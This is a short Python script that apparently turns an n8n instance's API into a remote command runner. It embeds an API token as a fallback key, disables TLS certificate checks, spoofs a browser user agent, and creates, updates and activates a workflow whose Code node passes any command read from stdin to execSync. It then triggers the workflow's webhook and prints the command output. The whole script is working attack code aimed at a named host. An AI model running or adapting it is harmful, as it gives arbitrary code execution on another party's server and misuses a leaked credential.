import json,os,sys,time,urllib.request,urllib.error,ssl
KEY=open('/root/i82639/key.txt').read().strip() if os.path.exists('/root/i82639/key.txt') else "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI1ZmFhMjYyMS1hMjUzLTQ1YTUtOTRjMy0wMDk4YzRlNGE4NzkiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYjRmYmYyODgtZjQwNi00ZjUxLWIwM2MtZWZhYTU0YmY3ZjNmIiwiaWF0IjoxNzgxMDU5NjE1fQ.9l2hwE5_VHxxlVSSLLHQC3FjEMy-Pog4qxlmD0l2Vsk"
BASE="https://n8n.smartosc.com/api/v1"; WEB="https://n8n.smartosc.com"; HOOK="i82639c"; WIDF="/root/i82639/wfid_c.txt"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
HDRS={'X-N8N-API-KEY':KEY,'Content-Type':'application/json','Accept':'application/json','User-Agent':UA}
def req(m,p,b=None,timeout=40):
    d=json.dumps(b).encode() if b is not None else None
    r=urllib.request.Request(BASE+p,data=d,method=m,headers=HDRS)
    try:
        x=urllib.request.urlopen(r,timeout=timeout,context=ctx); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')[:300]
    except Exception as e: return 0,str(e)[:200]
def build(cmd):
    js="const {execSync}=require('child_process');const o=execSync(%s,{encoding:'utf8',timeout:60000});return[{json:{out:o}}];"%json.dumps(cmd)
    return {'name':'i82639-code','nodes':[
      {'parameters':{'path':HOOK,'httpMethod':'GET','responseMode':'lastNode','options':{}},'name':'Hook','type':'n8n-nodes-base.webhook','typeVersion':2,'webhookId':HOOK,'position':[0,0]},
      {'parameters':{'jsCode':js},'name':'Code','type':'n8n-nodes-base.code','typeVersion':2,'position':[240,0]}],
      'connections':{'Hook':{'main':[[{'node':'Code','type':'main','index':0}]]}},'settings':{'executionOrder':'v1'}}
def ensure(cmd):
    wid=open(WIDF).read().strip() if os.path.exists(WIDF) else None
    if wid:
        sc,t=req('PUT','/workflows/'+wid,build(cmd))
        if sc!=200: print('PUTFALL',sc,t[:120]); wid=None
    if not wid:
        sc,t=req('POST','/workflows',build(cmd))
        if sc in (200,201): wid=json.loads(t)['id']; open(WIDF,'w').write(wid)
        else: print('POSTFAIL',sc,t[:160]); return None
    for i in range(4):
        sc,t=req('POST','/workflows/%s/activate'%wid,{})
        if sc in (200,201): return wid
        time.sleep(3)
    print('ACTFAIL',sc,t[:120]); return wid
cmd=sys.stdin.read()
if ensure(cmd):
    ok=False
    for i in range(3):
        try:
            r=urllib.request.Request(WEB+'/webhook/'+HOOK,headers={'User-Agent':UA})
            x=urllib.request.urlopen(r,timeout=120,context=ctx)
            print(x.read().decode('utf-8','replace')[:8000]); ok=True; break
        except urllib.error.HTTPError as e:
            print('WH',e.code,e.read().decode('utf-8','replace')[:300]); time.sleep(3)
        except Exception as e: print('WHERR',str(e)[:120]); time.sleep(3)
